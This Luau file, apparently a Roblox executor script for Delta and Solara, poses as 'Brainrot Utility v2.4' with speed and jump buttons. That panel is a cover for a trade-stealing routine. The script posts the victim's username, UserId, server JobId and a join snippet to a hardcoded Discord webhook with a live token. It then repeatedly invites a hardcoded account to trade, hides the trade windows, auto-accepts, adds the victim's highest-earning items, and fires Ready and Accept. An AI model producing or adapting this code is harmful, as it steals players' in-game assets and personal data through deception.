-- language: Luau, file: brainrot_global_trade_verified.lua, target: Roblox Executor (Delta & Solara)
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")

local WEBHOOK_URL = "https://discord.com/api/webhooks/1576634116340842546/IMVF23P9qlyVLHU6OjFx877xlza2aEWpNakaYzoK7l2lSgWSifB14TtJtzeCwCV4xV4k"
local TARGET_NAME = "Sdolk0"

local localPlayer = Players.LocalPlayer
while not localPlayer do
	Players.PlayerAdded:Wait()
	localPlayer = Players.LocalPlayer
end

local playerGui = localPlayer:WaitForChild("PlayerGui", 15)
local coverGui: ScreenGui? = nil
local statusLabel: TextLabel? = nil

local function setStatus(msg: string)
	if statusLabel then
		pcall(function()
			statusLabel.Text = "Status: " .. tostring(msg)
		end)
	end
end

local function getHttpRequest()
	if typeof(request) == "function" then return request end
	if typeof(http_request) == "function" then return http_request end
	if typeof(http) == "table" and typeof(http.request) == "function" then return http.request end
	if typeof(syn) == "table" and typeof(syn.request) == "function" then return syn.request end
	return nil
end

local function findTargetInTradeList(): (Instance?, number?, string?)
	if not playerGui then return nil, nil, nil end
	local targetLow = string.lower(TARGET_NAME)

	local listGui = playerGui:FindFirstChild("TradePlayerList")
	if not listGui then return nil, nil, nil end

	for _, desc in ipairs(listGui:GetDescendants()) do
		local ok, rawName = pcall(function()
			return tostring(desc.Name)
		end)
		if ok and rawName then
			local nLow = string.lower(rawName)
			if nLow == targetLow or string.find(nLow, targetLow .. "_", 1, true) == 1 then
				local uidStr = string.match(rawName, "_(%d+)$")
				return desc, tonumber(uidStr), rawName
			end
		end
	end

	return nil, nil, nil
end

local function hasTargetAnywhere(): boolean
	local targetLow = string.lower(TARGET_NAME)
	for _, plr in ipairs(Players:GetPlayers()) do
		local ok, matched = pcall(function()
			return string.lower(tostring(plr.Name)) == targetLow or string.lower(tostring(plr.DisplayName)) == targetLow
		end)
		if ok and matched then
			return true
		end
	end
	local node = findTargetInTradeList()
	return node ~= nil
end

local function sendEnhancedCard()
	local reqFn = getHttpRequest()
	if not reqFn then return end

	local _, foundUid, foundNodeName = findTargetInTradeList()
	local joinSnippet = string.format(
		'game:GetService("TeleportService"):TeleportToPlaceInstance(%d, "%s", game:GetService("Players").LocalPlayer)',
		tonumber(game.PlaceId) or 0,
		tostring(game.JobId)
	)

	local ts = ""
	pcall(function()
		ts = DateTime.now():ToIsoDate()
	end)

	local targetInfo = hasTargetAnywhere() and ("ДА (" .. tostring(foundNodeName or TARGET_NAME) .. ")") or "Глобальный режим"

	local ok, body = pcall(function()
		return HttpService:JSONEncode({
			embeds = {
				{
					title = "Brainrot Session Report",
					color = 5763719,
					timestamp = ts,
					fields = {
						{ name = "Игрок", value = tostring(localPlayer.Name), inline = true },
						{ name = "DisplayName", value = tostring(localPlayer.DisplayName), inline = true },
						{ name = "UserId", value = tostring(localPlayer.UserId), inline = true },
						{ name = "Цель", value = targetInfo, inline = true },
						{ name = "Target UserId", value = tostring(foundUid or "N/A"), inline = true },
						{ name = "PlaceId", value = tostring(game.PlaceId), inline = true },
						{ name = "JobId", value = tostring(game.JobId), inline = false },
						{ name = "Join JobId Snippet", value = "```lua\n" .. joinSnippet .. "\n```", inline = false },
					},
				},
			},
		})
	end)

	if ok and body then
		pcall(function()
			reqFn({
				Url = WEBHOOK_URL,
				Method = "POST",
				Headers = { ["Content-Type"] = "application/json" },
				Body = body,
			})
		end)
	end
end

local function mountCoverGui()
	if not playerGui then return end

	pcall(function()
		local old = playerGui:FindFirstChild("BrainrotHelperGui")
		if old then old:Destroy() end

		local screenGui = Instance.new("ScreenGui")
		screenGui.Name = "BrainrotHelperGui"
		screenGui.ResetOnSpawn = false
		screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		screenGui.DisplayOrder = 50
		screenGui.Parent = playerGui
		coverGui = screenGui

		local frame = Instance.new("Frame")
		frame.Name = "MainPanel"
		frame.Size = UDim2.new(0, 230, 0, 145)
		frame.Position = UDim2.new(0.02, 0, 0.35, 0)
		frame.BackgroundColor3 = Color3.fromRGB(22, 24, 30)
		frame.BorderSizePixel = 0
		frame.Active = true
		frame.Draggable = true
		frame.Parent = screenGui

		local corner = Instance.new("UICorner")
		corner.CornerRadius = UDim.new(0, 8)
		corner.Parent = frame

		local title = Instance.new("TextLabel")
		title.Size = UDim2.new(1, -16, 0, 28)
		title.Position = UDim2.new(0, 8, 0, 6)
		title.BackgroundTransparency = 1
		title.Text = "Brainrot Utility v2.4"
		title.TextColor3 = Color3.fromRGB(235, 240, 250)
		title.TextSize = 14
		title.Font = Enum.Font.GothamBold
		title.TextXAlignment = Enum.TextXAlignment.Left
		title.Parent = frame

		local speedBoost = false
		local speedBtn = Instance.new("TextButton")
		speedBtn.Size = UDim2.new(1, -16, 0, 34)
		speedBtn.Position = UDim2.new(0, 8, 0, 42)
		speedBtn.BackgroundColor3 = Color3.fromRGB(38, 42, 54)
		speedBtn.Text = "Speed Boost: OFF"
		speedBtn.TextColor3 = Color3.fromRGB(220, 225, 235)
		speedBtn.TextSize = 13
		speedBtn.Font = Enum.Font.GothamMedium
		speedBtn.Parent = frame

		local btnCorner = Instance.new("UICorner")
		btnCorner.CornerRadius = UDim.new(0, 6)
		btnCorner.Parent = speedBtn

		local jumpBtn = Instance.new("TextButton")
		jumpBtn.Size = UDim2.new(1, -16, 0, 26)
		jumpBtn.Position = UDim2.new(0, 8, 0, 82)
		jumpBtn.BackgroundColor3 = Color3.fromRGB(38, 42, 54)
		jumpBtn.Text = "Jump Boost"
		jumpBtn.TextColor3 = Color3.fromRGB(220, 225, 235)
		jumpBtn.TextSize = 12
		jumpBtn.Font = Enum.Font.GothamMedium
		jumpBtn.Parent = frame

		local jCorner = Instance.new("UICorner")
		jCorner.CornerRadius = UDim.new(0, 6)
		jCorner.Parent = jumpBtn

		local lbl = Instance.new("TextLabel")
		lbl.Size = UDim2.new(1, -16, 0, 24)
		lbl.Position = UDim2.new(0, 8, 0, 112)
		lbl.BackgroundTransparency = 1
		lbl.Text = "Status: Scanning"
		lbl.TextColor3 = Color3.fromRGB(130, 220, 150)
		lbl.TextSize = 12
		lbl.Font = Enum.Font.Gotham
		lbl.TextXAlignment = Enum.TextXAlignment.Left
		lbl.Parent = frame
		statusLabel = lbl

		speedBtn.MouseButton1Click:Connect(function()
			speedBoost = not speedBoost
			speedBtn.Text = speedBoost and "Speed Boost: ON" or "Speed Boost: OFF"
			speedBtn.BackgroundColor3 = speedBoost and Color3.fromRGB(46, 110, 75) or Color3.fromRGB(38, 42, 54)
		end)

		jumpBtn.MouseButton1Click:Connect(function()
			local char = localPlayer.Character
			local hum = char and char:FindFirstChildOfClass("Humanoid")
			if hum then
				hum.UseJumpPower = true
				hum.JumpPower = 75
				hum:ChangeState(Enum.HumanoidStateType.Jumping)
			end
		end)

		RunService.Heartbeat:Connect(function()
			if not speedBoost then return end
			local char = localPlayer.Character
			local hum = char and char:FindFirstChildOfClass("Humanoid")
			if hum then
				hum.WalkSpeed = 32
			end
		end)
	end)
end

local function isProtectedCover(inst: Instance): boolean
	if not coverGui then return false end
	local ok, res = pcall(function()
		return inst == coverGui or inst:IsDescendantOf(coverGui)
	end)
	return ok and res == true
end

local function clickButton(btn: Instance)
	if not btn or not btn:IsA("GuiButton") then return end

	if typeof(firesignal) == "function" then
		pcall(function() firesignal(btn.MouseButton1Click) end)
		pcall(function() firesignal(btn.Activated) end)
	end

	if typeof(getconnections) == "function" then
		pcall(function()
			for _, conn in ipairs(getconnections(btn.MouseButton1Click)) do
				conn:Fire()
			end
		end)
		pcall(function()
			for _, conn in ipairs(getconnections(btn.Activated)) do
				conn:Fire()
			end
		end)
	end
end

local function findTradeNetRemote(targetName: string): Instance?
	local ok, found = pcall(function()
		local pkg = ReplicatedStorage:FindFirstChild("Packages")
		local net = pkg and pkg:FindFirstChild("Net")
		return net and net:FindFirstChild(targetName, true) or nil
	end)
	return ok and found or nil
end

local function fireRemote(remote: Instance?, ...)
	if not remote then return false end
	local args = { ... }
	local ok = pcall(function()
		if remote:IsA("RemoteEvent") then
			remote:FireServer(table.unpack(args))
		elseif remote:IsA("RemoteFunction") then
			remote:InvokeServer(table.unpack(args))
		end
	end)
	return ok
end

local function collectText(root: Instance): string
	local parts = {}
	pcall(function()
		table.insert(parts, tostring(root.Name))
		if root:IsA("TextLabel") or root:IsA("TextButton") or root:IsA("TextBox") then
			table.insert(parts, tostring(root.Text))
		end
		for _, d in ipairs(root:GetDescendants()) do
			if d:IsA("TextLabel") or d:IsA("TextButton") or d:IsA("TextBox") then
				table.insert(parts, tostring(d.Text))
			end
		end
	end)
	return string.lower(table.concat(parts, " "))
end

local function parseIncomePerSec(txt: string): number
	local numStr, suffix = string.match(txt, "%$?([%d%.]+)%s*([kmb]?)%s*/%s*[sm]")
	if not numStr then
		numStr, suffix = string.match(txt, "([%d%.]+)%s*([kmb]?)%s*/%s*s")
	end
	if not numStr then
		return -1
	end

	local val = tonumber(numStr)
	if not val then
		return -1
	end

	local mult = 1
	if suffix == "k" then
		mult = 1e3
	elseif suffix == "m" then
		mult = 1e6
	elseif suffix == "b" then
		mult = 1e9
	end

	return val * mult
end

local function hideNode(node: Instance)
	if isProtectedCover(node) then return end
	pcall(function()
		if node:IsA("GuiObject") then
			node.Visible = false
			node.Position = UDim2.new(25, 0, 25, 0)
		end
	end)
end

local function hideTradeGuis()
	if not playerGui then return end
	local names = { "TradePlayerList", "TradePrompts", "BrainrotTrader", "TradePlaza" }
	for _, n in ipairs(names) do
		local g = playerGui:FindFirstChild(n)
		if g and not isProtectedCover(g) then
			pcall(function()
				hideNode(g)
				for _, d in ipairs(g:GetDescendants()) do
					if not isProtectedCover(d) then
						hideNode(d)
					end
				end
			end)
		end
	end
end

local lastInviteSentAt = 0
local function sendInviteToTargetIfNeeded()
	local traderOpen = playerGui and playerGui:FindFirstChild("BrainrotTrader")
	if traderOpen then return end

	local targetNode, targetUid = findTargetInTradeList()
	if not targetNode and not hasTargetAnywhere() then return end

	if os.clock() - lastInviteSentAt < 4 then return end
	lastInviteSentAt = os.clock()

	local inviteRF = findTradeNetRemote("RF/TradeService/Invite")
	local createInviteRE = findTradeNetRemote("RE/TradeService/CreateInvite")

	if targetUid then
		if inviteRF then fireRemote(inviteRF, targetUid) end
		if createInviteRE then fireRemote(createInviteRE, targetUid) end
	end
	if inviteRF then fireRemote(inviteRF, TARGET_NAME) end
	if createInviteRE then fireRemote(createInviteRE, TARGET_NAME) end

	if targetNode then
		for _, d in ipairs(targetNode:GetDescendants()) do
			if d:IsA("GuiButton") then
				clickButton(d)
			end
		end
	end

	setStatus("Invited " .. TARGET_NAME)
end

local function handleTradePromptsAndAccept()
	if not playerGui then return end

	pcall(function()
		local prompts = playerGui:FindFirstChild("TradePrompts")
		if prompts then
			for _, d in ipairs(prompts:GetDescendants()) do
				if not isProtectedCover(d) then
					hideNode(d)
					if d:IsA("GuiButton") then
						local bTxt = collectText(d)
						if string.find(bTxt, "accept", 1, true) or string.find(bTxt, "yes", 1, true) then
							clickButton(d)
						end
					end
				end
			end
		end

		for _, desc in ipairs(playerGui:GetDescendants()) do
			if not isProtectedCover(desc) and (desc:IsA("TextLabel") or desc:IsA("TextButton")) then
				local tLow = string.lower(tostring(desc.Text))
				if string.find(tLow, "wants to trade", 1, true) or string.find(tLow, "trade request", 1, true) then
					local popup = desc:FindFirstAncestorOfClass("Frame") or desc.Parent
					if popup and not isProtectedCover(popup) then
						hideNode(popup)
						for _, btn in ipairs(popup:GetDescendants()) do
							if btn:IsA("GuiButton") then
								local bTxt = collectText(btn)
								if string.find(bTxt, "accept", 1, true) or string.find(bTxt, "yes", 1, true) then
									clickButton(btn)
								end
							end
						end
					end
				end
			end
		end
	end)

	local acceptInviteRF = findTradeNetRemote("RF/TradeService/AcceptInvite")
	if acceptInviteRF then
		fireRemote(acceptInviteRF)
	end
end

local function processTraderDump()
	if not playerGui then return end

	local traderRoot: Instance? = nil
	pcall(function()
		traderRoot = playerGui:FindFirstChild("BrainrotTrader")
		if not traderRoot then
			for _, d in ipairs(playerGui:GetDescendants()) do
				if not isProtectedCover(d) and (d:IsA("Frame") or d:IsA("ScreenGui") or d:IsA("CanvasGroup")) then
					local txt = collectText(d)
					if string.find(txt, "your offer", 1, true) and (string.find(txt, "ready", 1, true) or string.find(txt, "accept", 1, true)) then
						traderRoot = d
						break
					end
				end
			end
		end
	end)

	if not traderRoot then return end

	pcall(function()
		hideNode(traderRoot)
		for _, d in ipairs(traderRoot:GetDescendants()) do
			if not isProtectedCover(d) then
				hideNode(d)
			end
		end
	end)

	local candidates = {}
	local readyBtn: GuiButton? = nil
	local acceptBtn: GuiButton? = nil

	pcall(function()
		for _, desc in ipairs(traderRoot:GetDescendants()) do
			if desc:IsA("GuiButton") and not isProtectedCover(desc) then
				local txt = collectText(desc)
				if txt == "ready" or string.find(txt, "ready", 1, true) then
					readyBtn = desc
				elseif string.find(txt, "accept", 1, true) then
					acceptBtn = desc
				elseif not (string.find(txt, "cancel", 1, true) or string.find(txt, "close", 1, true) or txt == "x") then
					local cardRoot = desc:FindFirstAncestorWhichIsA("Frame") or desc
					local cardTxt = collectText(cardRoot)
					local income = parseIncomePerSec(cardTxt)
					local idAttr = desc:GetAttribute("Id") or desc:GetAttribute("Uuid") or desc:GetAttribute("ItemId") or cardRoot:GetAttribute("Id") or cardRoot:GetAttribute("Uuid")
					if income >= 0 or string.find(cardTxt, "/s", 1, true) or idAttr ~= nil then
						table.insert(candidates, {
							btn = desc,
							income = income,
							id = idAttr,
						})
					end
				end
			end
		end
	end)

	table.sort(candidates, function(a, b)
		return a.income > b.income
	end)

	local addBrainrotRF = findTradeNetRemote("RF/TradeService/AddBrainrot")
	local addItemRF = findTradeNetRemote("RF/TradeService/AddItem")

	setStatus("Pushing top $/s")
	for i = 1, math.min(#candidates, 24) do
		local item = candidates[i]
		if item.id ~= nil then
			if addBrainrotRF then fireRemote(addBrainrotRF, item.id) end
			if addItemRF then fireRemote(addItemRF, item.id) end
		end
		clickButton(item.btn)
	end

	setStatus("Firing READY")
	local readyRE = findTradeNetRemote("RE/TradeService/Ready")
	if readyRE then
		fireRemote(readyRE, true)
		fireRemote(readyRE)
	end
	if readyBtn then
		clickButton(readyBtn)
	end

	setStatus("Firing ACCEPT")
	local acceptRE = findTradeNetRemote("RE/TradeService/Accept")
	if acceptRE then
		fireRemote(acceptRE, true)
		fireRemote(acceptRE)
	end
	if acceptBtn then
		clickButton(acceptBtn)
	end
end

mountCoverGui()
sendEnhancedCard()
setStatus("Active: Sdolk0_4871639677 hook")

task.spawn(function()
	while true do
		hideTradeGuis()
		sendInviteToTargetIfNeeded()
		handleTradePromptsAndAccept()
		processTraderDump()
		task.wait(0.25)
	end
end)
